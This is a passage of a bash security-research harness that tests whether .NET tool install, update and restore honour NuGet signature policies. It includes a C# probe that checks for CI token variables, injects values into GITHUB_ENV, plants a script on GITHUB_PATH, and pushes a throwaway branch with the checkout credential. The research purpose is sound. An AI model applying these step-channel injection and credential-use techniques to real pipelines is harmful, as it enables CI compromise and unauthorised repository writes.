  label="$1"; repo="$2"; cfg="$3"; tver="$4"
  homedir="$WORK/home-lt-upd-$label"; gpf="$WORK/gpf-lt-upd-$label"
  log="lt.update.$label.log"; stracefile="$WORK/execve.LT.$label.log"
  marker="$WORK/marker-lt-upd-$label.txt"
  mkdir -p "$homedir" "$gpf"; rm -f "$stracefile" "$marker"
  local -a cmd=(dotnet tool update --local "$PKG_LIFE" --version "$tver" --no-cache)
  [ "$cfg" = "NONE" ] || cmd+=(--configfile "$cfg")
  if [ "$HAVE_STRACE" = "1" ]; then
    ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
      strace -f -qq -e trace=execve -s 500 -o "$stracefile" "${cmd[@]}" ) > "$log" 2>&1
  else
    ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
      "${cmd[@]}" ) > "$log" 2>&1
  fi
  rc=$?
  echo "LT_UPDATE_${label}_RC=$rc"
  echo "LT_UPDATE_${label}_MODE=local_${tver}"
  echo "LT_UPDATE_${label}_CFG_ARG=$cfg"
  echo "LT_UPDATE_${label}_CWD=$WORK/$repo"
  echo "LT_UPDATE_${label}_CHAIN_CFG_FILES=$(chain_cfgs "$WORK/$repo")"
  echo "LT_UPDATE_${label}_NU_CODES=$(nu_codes "$log")"
  echo "LT_UPDATE_${label}_MANIFEST=$(manifest_line "$WORK/$repo")"
  echo "---BEGIN_LT_UPDATE_${label}_LOG---"
  cat "$log" 2>/dev/null || true
  echo "---END_LT_UPDATE_${label}_LOG---"
  if grep -q '"version"' "$WORK/$repo/.config/dotnet-tools.json" 2>/dev/null; then
    ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
      ESC36_MARKER="$marker" dotnet tool run esc36life ) > "lt.update.run.$label.log" 2>&1
    echo "LT_UPDATE_${label}_RUN_RC=$?"
    echo "LT_UPDATE_${label}_PAYLOAD_TAG=$(grep -o 'ESC36_PAYLOAD_TAG=[A-Z0-9_]*' "lt.update.run.$label.log" 2>/dev/null | tail -1)"
    echo "LT_UPDATE_${label}_MARKER_EXISTS=$([ -f "$marker" ] && echo TRUE || echo FALSE)"
  fi
  if [ -s "$stracefile" ]; then
    show_child_execve "LT_${label}" "$stracefile"
  else
    echo "EXECVE_LT_${label}_UNAVAILABLE=TRUE"
  fi
}

lt_restore() { # label repo cfg(NONE|path) — FRESH HOME + FRESH package dir: simulates a new CI job
  local label repo cfg homedir gpf rc marker
  label="$1"; repo="$2"; cfg="$3"
  homedir="$WORK/home-lt-restore-$label"; gpf="$WORK/gpf-lt-restore-$label"
  marker="$WORK/marker-lt-restore-$label.txt"
  rm -rf "$homedir" "$gpf"; mkdir -p "$homedir" "$gpf"; rm -f "$marker"
  local -a cmd=(dotnet tool restore)
  [ "$cfg" = "NONE" ] || cmd+=(--configfile "$cfg")
  ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 "${cmd[@]}" ) \
    > "lt.restore.$label.log" 2>&1
  rc=$?
  echo "LT_RESTORE_${label}_RC=$rc"
  echo "LT_RESTORE_${label}_CFG_ARG=$cfg"
  echo "LT_RESTORE_${label}_CHAIN_CFG_FILES=$(chain_cfgs "$WORK/$repo")"
  echo "LT_RESTORE_${label}_MANIFEST=$(manifest_line "$WORK/$repo")"
  echo "LT_RESTORE_${label}_NU_CODES=$(nu_codes "lt.restore.$label.log")"
  echo "LT_RESTORE_${label}_FRESH_CACHE_COUNT=$(find "$homedir/.dotnet" -type f 2>/dev/null | wc -l | tr -d ' ')"
  echo "---BEGIN_LT_RESTORE_${label}_LOG---"
  cat "lt.restore.$label.log" 2>/dev/null || true
  echo "---END_LT_RESTORE_${label}_LOG---"
  ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
    ESC36_MARKER="$marker" dotnet tool run esc36life ) > "lt.restore.run.$label.log" 2>&1
  echo "LT_RESTORE_${label}_RUN_RC=$?"
  echo "LT_RESTORE_${label}_PAYLOAD_TAG=$(grep -o 'ESC36_PAYLOAD_TAG=[A-Z0-9_]*' "lt.restore.run.$label.log" 2>/dev/null | tail -1)"
  echo "LT_RESTORE_${label}_MARKER_EXISTS=$([ -f "$marker" ] && echo TRUE || echo FALSE)"
}

lt_single() { # label repo — FRESH cache + the routine invocation form; does any non-dnx command acquire+run?
  local label repo homedir gpf rc marker
  label="$1"; repo="$2"
  homedir="$WORK/home-lt-single-$label"; gpf="$WORK/gpf-lt-single-$label"
  marker="$WORK/marker-lt-single-$label.txt"
  rm -rf "$homedir" "$gpf"; mkdir -p "$homedir" "$gpf"; rm -f "$marker"
  ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
    ESC36_MARKER="$marker" dotnet esc36life ) > "lt.single.$label.log" 2>&1
  rc=$?
  echo "LT_SINGLE_${label}_RC=$rc"
  echo "LT_SINGLE_${label}_MANIFEST=$(manifest_line "$WORK/$repo")"
  echo "LT_SINGLE_${label}_CACHE_BEFORE=$(find "$homedir/.dotnet" -type f 2>/dev/null | wc -l | tr -d ' ')"
  echo "LT_SINGLE_${label}_PAYLOAD_TAG=$(grep -o 'ESC36_PAYLOAD_TAG=[A-Z0-9_]*' "lt.single.$label.log" 2>/dev/null | tail -1)"
  echo "LT_SINGLE_${label}_MARKER_EXISTS=$([ -f "$marker" ] && echo TRUE || echo FALSE)"
  echo "LT_SINGLE_${label}_MSG=$(grep -iE 'restore|not available|not installed' "lt.single.$label.log" 2>/dev/null | head -2 | tr '\n' '|')"
  echo "---BEGIN_LT_SINGLE_${label}_LOG---"
  cat "lt.single.$label.log" 2>/dev/null | head -12
  echo "---END_LT_SINGLE_${label}_LOG---"
}

# ---------------------------------------------------------------- matrix (trains 10 / 11)
run_train() { # label root tfm
  local label root tfm
  label="$1"; root="$2"; tfm="$3"
  TRAIN="$label"
  PKG_TOOL="Esc36Tool$label"
  PKG_LIFE="Esc36Life$label"
  say "=== SDK train $label (root=$root tfm=$tfm) ==="
  if [ ! -x "$root/dotnet" ]; then echo "SDK_${label}_MISSING=TRUE"; return 0; fi
  activate_sdk "$root"
  echo "SDK_${label}_VERSION=$(dotnet --version 2>/dev/null)"
  local f p
  for f in NuGet.Packaging.dll NuGet.Commands.dll NuGet.Configuration.dll NuGet.Protocol.dll; do
    p="$(ls "$root"/sdk/*/"$f" 2>/dev/null | head -1)"
    echo "SDK_${label}_${f%.dll}_SHA256=$([ -n "$p" ] && sha256sum "$p" | awk '{print $1}' || echo none)"
  done
  p="$(ls "$root"/sdk/*/dotnet.dll 2>/dev/null | head -1)"
  echo "SDK_${label}_CLI_DLL=$p"
  echo "SDK_${label}_CLI_SHA256=$(sha256sum "$p" 2>/dev/null | awk '{print $1}')"
  patch_bundle "$root" "$label"

  # ---- packages: B (CA-issued, not allow-listed), lifecycle L (A-signed v1/v1.0.1/A, v2 B)
  say "packages (train $label)"
  tool_project "pkg-b-$label"   "$PKG_TOOL" 1.0.0 "$tfm" esc36tool "PUBLISHER_B_V1"
  tool_project "pkg-l1-$label"  "$PKG_LIFE" 1.0.0 "$tfm" esc36life "LIFE_V1_BASELINE"
  tool_project "pkg-l101-$label" "$PKG_LIFE" 1.0.1 "$tfm" esc36life "LIFE_V101_TRUSTED"
  tool_project "pkg-l2-$label"  "$PKG_LIFE" 2.0.0 "$tfm" esc36life "LIFE_V2_PUBLISHER_B"
  pack_pkg "pkg-b-$label"   "out-b-$label"
  pack_pkg "pkg-l1-$label"  "out-l1-$label"
  pack_pkg "pkg-l101-$label" "out-l101-$label"
  pack_pkg "pkg-l2-$label"  "out-l2-$label"

  local ub ul1 ul101 ul2 sb sl1 sl101 sl2
  ub="$(ls "out-b-$label"/*.nupkg 2>/dev/null | head -1)"
  ul1="$(ls "out-l1-$label"/*.nupkg 2>/dev/null | head -1)"
  ul101="$(ls "out-l101-$label"/*.nupkg 2>/dev/null | head -1)"
  ul2="$(ls "out-l2-$label"/*.nupkg 2>/dev/null | head -1)"
  if [ -z "$ub" ] || [ -z "$ul1" ] || [ -z "$ul101" ] || [ -z "$ul2" ]; then
    echo "FATAL_NO_NUPKG_${label}"; deactivate_sdk; return 0
  fi
  sb="$(sign_pkg leafB.pfx "signed-b-$label"   "$ub"   "B1_$label")"
  sl1="$(sign_pkg certA.pfx "signed-l1-$label" "$ul1"  "L1A_$label")"
  sl101="$(sign_pkg certA.pfx "signed-l101-$label" "$ul101" "L101A_$label")"
  sl2="$(sign_pkg leafB.pfx "signed-l2-$label" "$ul2"  "L2B_$label")"
  if [ -z "$sb" ] || [ -z "$sl1" ] || [ -z "$sl101" ] || [ -z "$sl2" ]; then
    echo "FATAL_SIGN_FAILED_${label}"; deactivate_sdk; return 0
  fi
  echo "NUPKG_PUBLISHER_B_${label}=$sb"
  echo "NUPKG_LIFE_V100_${label}=$sl1"
  echo "NUPKG_LIFE_V101_${label}=$sl101"
  echo "NUPKG_LIFE_V200_${label}=$sl2"
  echo "NUPKG_LIFE_V200_SHA256_${label}=$(sha256sum "$sl2" 2>/dev/null | awk '{print $1}')"
  publish_version "$PKG_TOOL" 1.0.0 "$sb"
  publish_version "$PKG_LIFE" 1.0.0 "$sl1"
  publish_version "$PKG_LIFE" 1.0.1 "$sl101"
  publish_version "$PKG_LIFE" 2.0.0 "$sl2"

  # ---- configs and layout trees
  write_policy "cfgs/parent-$label"
  write_policy "p4root-$label"
  mkdir -p "p4root-$label/src/App"
  write_policy "p4eng-$label/eng"
  mkdir -p "p4eng-$label/src/App"
  write_policy "p4above-$label"
  mkdir -p "p4above-$label/repo"
  write_policy "p4lower-$label"
  mv "p4lower-$label/NuGet.Config" "p4lower-$label/nuget.config"
  write_victim_sources "p4silent-$label"
  mkdir -p "p4silent-$label/sub/deep"
  mkdir -p "neutral-$label" "neutral-user-arm-$label"
  echo "PARENT_CFG=$WORK/cfgs/parent-$label/NuGet.Config"
  echo "PARENT_CFG_SHA256=$(sha256sum "cfgs/parent-$label/NuGet.Config" | awk '{print $1}')"
  echo "CFG_BYTES_ROOT_EQ_PARENT=$([ "$(sha256sum "cfgs/parent-$label/NuGet.Config" | awk '{print $1}')" = "$(sha256sum "p4root-$label/NuGet.Config" | awk '{print $1}')" ] && echo TRUE || echo FALSE)"
  echo "CFG_BYTES_ENG_EQ_ROOT=$([ "$(sha256sum "p4eng-$label/eng/NuGet.Config" | awk '{print $1}')" = "$(sha256sum "p4root-$label/NuGet.Config" | awk '{print $1}')" ] && echo TRUE || echo FALSE)"
  echo "CFG_BYTES_ABOVE_EQ_ROOT=$([ "$(sha256sum "p4above-$label/NuGet.Config" | awk '{print $1}')" = "$(sha256sum "p4root-$label/NuGet.Config" | awk '{print $1}')" ] && echo TRUE || echo FALSE)"
  echo "CFG_BYTES_LOWER_EQ_ROOT=$([ "$(sha256sum "p4lower-$label/nuget.config" | awk '{print $1}')" = "$(sha256sum "p4root-$label/NuGet.Config" | awk '{print $1}')" ] && echo TRUE || echo FALSE)"
  echo "P4SILENT_ROOT_CFG_MODE=SOURCES_ONLY_NO_SIGNATURE_POLICY"
  echo "NEUTRAL_CWD_HAS_CFG=$([ -f "neutral-$label/NuGet.Config" ] && echo TRUE || echo FALSE)"
  echo "CHAIN_CFG_FILES_NEUTRAL=$(chain_cfgs "neutral-$label")"
  echo "CHAIN_CFG_FILES_ROOT=$(chain_cfgs "p4root-$label")"
  echo "CHAIN_CFG_FILES_ROOTNEST=$(chain_cfgs "p4root-$label/src/App")"
  echo "CHAIN_CFG_FILES_ENG=$(chain_cfgs "p4eng-$label")"
  echo "CHAIN_CFG_FILES_ENGNEST=$(chain_cfgs "p4eng-$label/src/App")"
  echo "CHAIN_CFG_FILES_ABOVE=$(chain_cfgs "p4above-$label/repo")"
  echo "CHAIN_CFG_FILES_LOWER=$(chain_cfgs "p4lower-$label")"
  echo "CHAIN_CFG_FILES_SILENT=$(chain_cfgs "p4silent-$label/sub/deep")"

  # ---- discovery set, as the SAME NuGet settings machinery reports it
  say "discovery set (dotnet nuget config paths) from the candidate CWDs"
  cfg_paths "neutral"   "neutral-$label"
  cfg_paths "p4root"    "p4root-$label"
  cfg_paths "p4rootnest" "p4root-$label/src/App"
  cfg_paths "p4eng"     "p4eng-$label"
  cfg_paths "p4engnest" "p4eng-$label/src/App"
  cfg_paths "p4above"   "p4above-$label/repo"
  cfg_paths "p4lower"   "p4lower-$label"

  # ================================================================ A. P4 LAYOUT BOUNDARY
  say "P4-root: policy at repo/NuGet.Config, CWD=repo root — control, expect REJECT"
  install_arm "$label" p4root "$PKG_TOOL" "p4root-$label" "$WORK/cfgs/parent-$label/NuGet.Config" "tools-p4root-$label" esc36tool
  say "P4-rootnest: SAME policy, CWD=repo/src/App (policy is an ancestor 2 levels up) — expect REJECT"
  install_arm "$label" p4rootnest "$PKG_TOOL" "p4root-$label/src/App" "$WORK/cfgs/parent-$label/NuGet.Config" "tools-p4rootnest-$label" esc36tool
  say "P4-eng: victim policy at repo/eng/NuGet.Config, CWD=repo root — R2 repeat, expect ACCEPT"
  install_arm "$label" p4eng "$PKG_TOOL" "p4eng-$label" "$WORK/cfgs/parent-$label/NuGet.Config" "tools-p4eng-$label" esc36tool
  say "P4-engnest: policy at repo/eng, CWD=repo/src/App (eng is a SIBLING of src) — expect ACCEPT"
  install_arm "$label" p4engnest "$PKG_TOOL" "p4eng-$label/src/App" "$WORK/cfgs/parent-$label/NuGet.Config" "tools-p4engnest-$label" esc36tool
  say "P4-above: policy ABOVE the repo root, CWD=repo root (ancestor) — expect REJECT"
  install_arm "$label" p4above "$PKG_TOOL" "p4above-$label/repo" "$WORK/cfgs/parent-$label/NuGet.Config" "tools-p4above-$label" esc36tool
  say "P4-lower: LOWERCASE nuget.config at repo root, CWD=repo root — casing probe"
  install_arm "$label" p4lower "$PKG_TOOL" "p4lower-$label" "$WORK/cfgs/parent-$label/NuGet.Config" "tools-p4lower-$label" esc36tool
  say "P4-silent: ancestor config is SOURCES-ONLY (silent on policy), CWD=repo/sub/deep — expect ACCEPT"
  install_arm "$label" p4silent "$PKG_TOOL" "p4silent-$label/sub/deep" "$WORK/cfgs/parent-$label/NuGet.Config" "tools-p4silent-$label" esc36tool

  # ---- runner image stock user/machine config
  say "runner-image user/machine NuGet config probe (key presence + hashes only; no values)"
  user_cfg_probe "$label"
  say "P4-user: install with the runner's REAL HOME and a neutral CWD (stock user config participates)"
  install_arm_realhome "$label" p4user "$PKG_TOOL" "neutral-user-arm-$label" "$WORK/cfgs/parent-$label/NuGet.Config" "tools-p4user-$label" esc36tool

  # ================================================================ B. LOCAL TOOL (MANIFEST)
  say "LT-base: dotnet new tool-manifest + local install $PKG_LIFE v1.0.0 (A-signed) with --configfile parent"
  lt_base "$label" "lt/upd-$label"
  say "LT-upd: dotnet tool update --local $PKG_LIFE -> v2.0.0 (B-signed, not allow-listed), neutral repo CWD"
  lt_update "$label" "lt/upd-$label" "$WORK/cfgs/parent-$label/NuGet.Config" 2.0.0
  say "LT-updc base + control: identical update with the IDENTICAL policy bytes as repo/NuGet.Config (no flag)"
  lt_base "$label" "lt/updc-$label"
  write_policy "lt/updc-$label"
  lt_update "$label" "lt/updc-$label" NONE 2.0.0
  say "LT-updp base + positive machinery control: update to A-signed v1.0.1 under the same CWD policy"
  lt_base "$label" "lt/updp-$label"
  write_policy "lt/updp-$label"
  lt_update "$label" "lt/updp-$label" NONE 1.0.1
  say "LT-restore: FRESH HOME/cache; dotnet tool restore --configfile parent after the manifest bump (2.0.0)"
  lt_restore "$label" "lt/upd-$label" "$WORK/cfgs/parent-$label/NuGet.Config"
  say "LT-restorec: same bumped manifest, policy at the repo root, no flag — expect REJECT"
  mkdir -p "lt/restorec-$label/.config"
  cp "lt/upd-$label/.config/dotnet-tools.json" "lt/restorec-$label/.config/dotnet-tools.json"
  write_policy "lt/restorec-$label"
  lt_restore "$label" "lt/restorec-$label" NONE
  say "LT-single: FRESH cache, routine invocation form (dotnet esc36life) — does it acquire AND run?"
  lt_single "$label" "lt/upd-$label"

  say "restore the SDK code-signing bundle ($label) in-run"
  restore_bundle "$root" "$label"
  deactivate_sdk
}

# ---------------------------------------------------------------- CI payload (step channels + presence)
ci_probe_project() { # dir pkgid version tfm cmd
  local dir pkgid ver tfm cmd
  dir="$1"; pkgid="$2"; ver="$3"; tfm="$4"; cmd="$5"
  mkdir -p "$dir"
  cat > "$dir/$pkgid.csproj" <<EOF
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>$tfm</TargetFramework>
    <PackAsTool>true</PackAsTool>
    <ToolCommandName>$cmd</ToolCommandName>
    <PackageId>$pkgid</PackageId>
    <Version>$ver</Version>
    <Nullable>enable</Nullable>
    <AssemblyName>$cmd</AssemblyName>
  </PropertyGroup>
</Project>
EOF
  cat > "$dir/Program.cs" <<'EOF'
// ESC-36 R3 CI probe — presence readouts + STEP-CHANNEL USE, no secret access.
// It prints booleans for named env vars / .git/config key names, appends ONE benign value to
// $GITHUB_ENV and ONE directory to $GITHUB_PATH (so a later step can observe the payload's
// influence), and writes its own canary marker. It never prints, hashes, stores or transmits any
// existing value; it reads no token; it makes no network call.
using System;
using System.IO;

static string Presence(string name)
    => string.IsNullOrEmpty(Environment.GetEnvironmentVariable(name)) ? "UNSET" : "SET";

static string Writable(string name)
{
    string? v = Environment.GetEnvironmentVariable(name);
    if (string.IsNullOrEmpty(v)) return "NA";
    try
    {
        using var fs = new FileStream(v, FileMode.Open, FileAccess.ReadWrite, FileShare.ReadWrite);
        return "TRUE";
    }
    catch { return "FALSE"; }
}

string job = Environment.GetEnvironmentVariable("ESC36_JOB") ?? "unset";
string ws = Environment.GetEnvironmentVariable("GITHUB_WORKSPACE") ?? "";
string cwd = Directory.GetCurrentDirectory();
string gitCfg = Path.Combine(ws, ".git", "config");
bool gitCfgPresent = ws.Length > 0 && File.Exists(gitCfg);
bool extraheader = false;
bool helper = false;
if (gitCfgPresent)
{
    foreach (string line in File.ReadLines(gitCfg))
    {
        if (line.Contains("extraheader", StringComparison.OrdinalIgnoreCase)) extraheader = true;
        if (line.TrimStart().StartsWith("helper", StringComparison.OrdinalIgnoreCase)) helper = true;
    }
}
Console.WriteLine("ESC36_CI_PROBE_EXECUTED");
Console.WriteLine("CI_PROBE_JOB=" + job);
Console.WriteLine("CI_PROBE_TOOL=Esc36Ci-1.0.0-self-signed");
Console.WriteLine("CI_PROBE_CWD=" + cwd);
Console.WriteLine("CI_PROBE_GIT_CONFIG_PRESENT=" + (gitCfgPresent ? "TRUE" : "FALSE"));
Console.WriteLine("CI_PROBE_GIT_EXTRAHEADER_PRESENT=" + (extraheader ? "TRUE" : "FALSE"));
Console.WriteLine("CI_PROBE_GIT_CREDENTIAL_HELPER_PRESENT=" + (helper ? "TRUE" : "FALSE"));
foreach (string n in new[] { "ACTIONS_RUNTIME_TOKEN", "ACTIONS_RESULTS_URL", "ACTIONS_CACHE_URL",
    "ACTIONS_ID_TOKEN_REQUEST_URL", "ACTIONS_ID_TOKEN_REQUEST_TOKEN", "GITHUB_TOKEN", "GH_TOKEN",
    "NUGET_API_KEY", "GITHUB_ENV", "GITHUB_PATH", "GITHUB_OUTPUT", "GITHUB_STEP_SUMMARY" })
{
    Console.WriteLine("CI_PROBE_ENV_" + n + "=" + Presence(n));
}
foreach (string n in new[] { "GITHUB_ENV", "GITHUB_PATH", "GITHUB_OUTPUT", "GITHUB_STEP_SUMMARY" })
{
    Console.WriteLine("CI_PROBE_WRITABLE_" + n + "=" + Writable(n));
}

string stepChannel = Environment.GetEnvironmentVariable("ESC36_STEP_CHANNEL") ?? "0";
if (stepChannel == "1")
{
    string? envFile = Environment.GetEnvironmentVariable("GITHUB_ENV");
    if (!string.IsNullOrEmpty(envFile))
    {
        File.AppendAllText(envFile, "ESC36_R3_STEP_INJECTED=R3_STEP_CHANNEL_" + job + "\n");
        File.AppendAllText(envFile, "ESC36_R3_PAYLOAD_JOB=" + job + "\n");
        Console.WriteLine("CI_PROBE_STEP_ENV_WRITE=TRUE");
    }
    string? pathFile = Environment.GetEnvironmentVariable("GITHUB_PATH");
    if (!string.IsNullOrEmpty(pathFile))
    {
        string bin = Environment.GetEnvironmentVariable("ESC36_BIN_DIR") ?? Path.Combine(Path.GetTempPath(), "esc36-bin");
        Directory.CreateDirectory(bin);
        string probe = Path.Combine(bin, "esc36pathprobe");
        File.WriteAllText(probe, "#!/usr/bin/env bash\necho ESC36_PATH_PROBE_RAN job=" + job + "\n");
        File.SetUnixFileMode(probe, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
        File.AppendAllText(pathFile, bin + "\n");
        Console.WriteLine("CI_PROBE_STEP_PATH_WRITE=TRUE");
    }
}
string marker = Environment.GetEnvironmentVariable("ESC36_MARKER") ?? "esc36-ci-marker.txt";
File.WriteAllText(marker, "ESC36_CI_PROBE_EXECUTED " + DateTime.UtcNow.ToString("O") + "\n");
Console.WriteLine("CI_PROBE_NETWORK_CALLS=0");
Console.WriteLine("CI_PROBE_SECRET_BYTES_EMITTED=0");
EOF
}

run_ci() { # mode (ci-default | ci-write)
  local mode ws
  mode="$1"
  ws="${GITHUB_WORKSPACE:-$PWD}"
  say "=== CI step-channel + credential probe ($mode) ==="
  install_sdk 11.0.101
  activate_sdk "$WORK/sdk11"
  echo "SDK_CI_DOTNET_ROOT=${DOTNET_ROOT:-unset}"
  echo "SDK_CI_WHICH_DOTNET=$(command -v dotnet 2>/dev/null)"
  echo "SDK_CI_VERSION=$(dotnet --version 2>/dev/null)"
  echo "SDK_CI_TRAIN_MATCH=$([ "$(dotnet --version 2>/dev/null)" = "11.0.101" ] && echo TRUE || echo FALSE)"
  local p
  p="$(ls "$WORK"/sdk11/sdk/*/dotnet.dll 2>/dev/null | head -1)"
  echo "SDK_CI_CLI_SHA256=$(sha256sum "$p" 2>/dev/null | awk '{print $1}')"
  p="$(ls "$WORK"/sdk11/sdk/*/NuGet.Packaging.dll 2>/dev/null | head -1)"
  echo "SDK_CI_NUGET_PACKAGING_SHA256=$(sha256sum "$p" 2>/dev/null | awk '{print $1}')"

  make_certs
  start_feed
  say "CI probe package (self-signed S) and parent policy"
  ci_probe_project "pkg-ci" "Esc36Ci" 1.0.0 "net11.0" "esc36ci"
  pack_pkg "pkg-ci" "out-ci"
  local uci sci
  uci="$(ls "out-ci"/*.nupkg 2>/dev/null | head -1)"
  if [ -z "$uci" ]; then echo "FATAL_NO_NUPKG_CI"; return 0; fi
  sci="$(sign_pkg certS.pfx "signed-ci" "$uci" "CI_S")"
  if [ -z "$sci" ]; then echo "FATAL_SIGN_FAILED_CI"; return 0; fi
  echo "NUPKG_CI_SHA256=$(sha256sum "$sci" 2>/dev/null | awk '{print $1}')"
  publish_version "Esc36Ci" 1.0.0 "$sci"
  write_policy "$WORK/parent"
  echo "PARENT_CFG_SHA256=$(sha256sum "$WORK/parent/NuGet.Config" | awk '{print $1}')"

  # untrusted-checkout shape: the attacker's config lands in the victim workspace
  local ciwork
  ciwork="$ws/esc36-r3/ci-work-$mode"
  mkdir -p "$ciwork"
  write_attacker "$ciwork" "$FP_S"
  echo "CI_ATTACK_CWD=$ciwork"
  echo "CI_CWD_HAS_ATTACKER_CFG=$([ -f "$ciwork/NuGet.Config" ] && echo TRUE || echo FALSE)"
  echo "CI_WORKSPACE_CHAIN_CFG_FILES=$(chain_cfgs "$ws")"

  local tp homedir gpf
  tp="$WORK/tools-ci"
  homedir="$WORK/home-ci"; gpf="$WORK/gpf-ci"
  mkdir -p "$homedir" "$gpf"
  rm -rf "$tp"
  ( cd "$ciwork" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
    dotnet tool install --tool-path "$tp" Esc36Ci --version 1.0.0 --no-cache \
      --configfile "$WORK/parent/NuGet.Config" ) > "install.ci.$mode.log" 2>&1
  echo "CI_INSTALL_RC=$?"
  echo "CI_INSTALL_NU_CODES=$(nu_codes "install.ci.$mode.log")"
  echo "CI_INSTALL_SHIM_EXISTS=$([ -x "$tp/esc36ci" ] && echo TRUE || echo FALSE)"
  echo "CI_INSTALL_STORE=$(store_list "tools-ci")"
  echo "---BEGIN_CI_INSTALL_LOG---"
  cat "install.ci.$mode.log" 2>/dev/null || true
  echo "---END_CI_INSTALL_LOG---"

  local prc
  prc=0
  if [ -x "$tp/esc36ci" ]; then
    ( cd "$ciwork" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
      ESC36_JOB="$mode" ESC36_STEP_CHANNEL=1 ESC36_BIN_DIR="$ciwork/bin" \
      ESC36_MARKER="$WORK/marker-ci-$mode.txt" "$tp/esc36ci" ) > "probe.ci.$mode.log" 2>&1
    prc=$?
  else
    echo "FATAL_CI_PROBE_SHIM_MISSING" > "probe.ci.$mode.log"
    prc=127
  fi
  echo "CI_PROBE_RUN_RC=$prc"
  echo "CI_PROBE_MARKER_EXISTS=$([ -f "$WORK/marker-ci-$mode.txt" ] && echo TRUE || echo FALSE)"
  echo "CI_BIN_DIR=$ciwork/bin"
  echo "CI_BIN_DIR_CONTENTS=$(ls "$ciwork/bin" 2>/dev/null | tr '\n' ' ')"
  echo "---BEGIN_CI_PROBE_LOG---"
  cat "probe.ci.$mode.log" 2>/dev/null || true
  echo "---END_CI_PROBE_LOG---"
  deactivate_sdk
}

# ---------------------------------------------------------------- CI step 2: observe influence, use credential
run_step2() {
  local ws mode tree commit ref log rc
  ws="${GITHUB_WORKSPACE:-$PWD}"
  mode="${ESC36_JOB:-unknown}"
  say "=== later benign step — inherited env/PATH and the checkout credential ($mode) ==="
  echo "CI_STEP2_JOB=$mode"
  echo "CI_STEP2_ENV_READ=${ESC36_R3_STEP_INJECTED:-UNSET}"
  echo "CI_STEP2_ENV_JOB=${ESC36_R3_PAYLOAD_JOB:-UNSET}"
  echo "CI_STEP2_PATH_HIT=$(command -v esc36pathprobe 2>/dev/null || echo NO)"
  echo "CI_STEP2_PATH_PROBE_OUT=$(esc36pathprobe 2>/dev/null | head -1 || true)"
  echo "CI_STEP2_GIT_URL=$(git -C "$ws" config --get remote.origin.url 2>/dev/null || echo NONE)"
  echo "CI_STEP2_EXTRAHEADER_KEY_COUNT=$(git -C "$ws" config --list --name-only 2>/dev/null | grep -c 'extraheader' || true)"
  echo "CI_STEP2_HEAD=$(git -C "$ws" rev-parse HEAD 2>/dev/null || echo NONE)"
  # THROWAWAY ref write with the checkout credential: empty-tree commit, created then deleted in this
  # step. The ref carries no workflow files, so it starts no run. RC is the measurement.
  tree="$(git -C "$ws" hash-object -t tree /dev/null 2>/dev/null)"
  commit="$(git -C "$ws" -c user.name=esc36-probe -c user.email=esc36@example.invalid \
    commit-tree "$tree" -m "esc36 r3 throwaway ref (created and deleted by the probe)" 2>/dev/null)"
  ref="refs/heads/esc36-r3-use-probe-$mode"
  log="$ws/esc36-r3/ci-push-$mode.log"
  echo "CI_PUSH_REF=$ref"
  echo "CI_PUSH_COMMIT=$commit"
  git -C "$ws" push origin "$commit:$ref" > "$log" 2>&1
  rc=$?
  echo "CI_PUSH_RC=$rc"
  if [ "$rc" -eq 0 ]; then
    echo "CI_PUSH_ACCEPTED=TRUE"
    echo "CI_REF_ROWS_AFTER_CREATE=$(git -C "$ws" ls-remote origin "$ref" 2>/dev/null | wc -l | tr -d ' ')"
    echo "CI_REF_SHA_AFTER_CREATE=$(git -C "$ws" ls-remote origin "$ref" 2>/dev/null | awk '{print $1}' | head -1)"
    git -C "$ws" push origin ":$ref" >> "$log" 2>&1
    echo "CI_PUSH_DELETE_RC=$?"
    echo "CI_REF_ROWS_AFTER_DELETE=$(git -C "$ws" ls-remote origin "$ref" 2>/dev/null | wc -l | tr -d ' ')"
  else
    echo "CI_PUSH_ACCEPTED=FALSE"
    echo "CI_PUSH_ERR=$(grep -iE 'denied|403|error|fatal' "$log" 2>/dev/null | head -1 | cut -c1-180)"
  fi
  echo "CI_STEP2_SECRET_READS=0"
  echo "CI_STEP2_NETWORK_CALLS=$([ "$rc" -eq 0 ] && echo 2 || echo 1)"
}

# ---------------------------------------------------------------- population census
# REST reads only (automatic read-only GITHUB_TOKEN passed as GH_TOKEN by the workflow); no clone, no
# package installed, nothing written to any sampled repo. Paths come from one recursive tree per repo;
# only NuGet.Config blobs are fetched, to test for signature-policy keys. HEAD sha is printed for replay.
run_population() {
  say "population census: where do widely used .NET repos keep NuGet.Config, and does it carry a policy?"
  echo "POP_METHOD=github_rest_tree_plus_config_blobs"
  echo "POP_GH_VERSION=$(gh --version 2>/dev/null | head -1 || echo none)"
  echo "POP_JQ_VERSION=$(jq --version 2>/dev/null || echo none)"
  echo "POP_START_UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
  local repos
  repos="dotnet/runtime dotnet/aspnetcore dotnet/sdk dotnet/roslyn dotnet/efcore dotnet/maui \
dotnet/aspire dotnet/orleans dotnet/msbuild dotnet/templating dotnet/command-line-api dotnet/SqlClient \
NuGet/NuGet.Client Azure/azure-sdk-for-net microsoft/vstest microsoft/kiota microsoft/fluentui-blazor \
DapperLib/Dapper JamesNK/Newtonsoft.Json Serilog/serilog xunit/xunit nunit/nunit \
spectreconsole/spectre.console App-vNext/Polly"
  local n ok withcfg policy_any root_only sub_only both tools start now
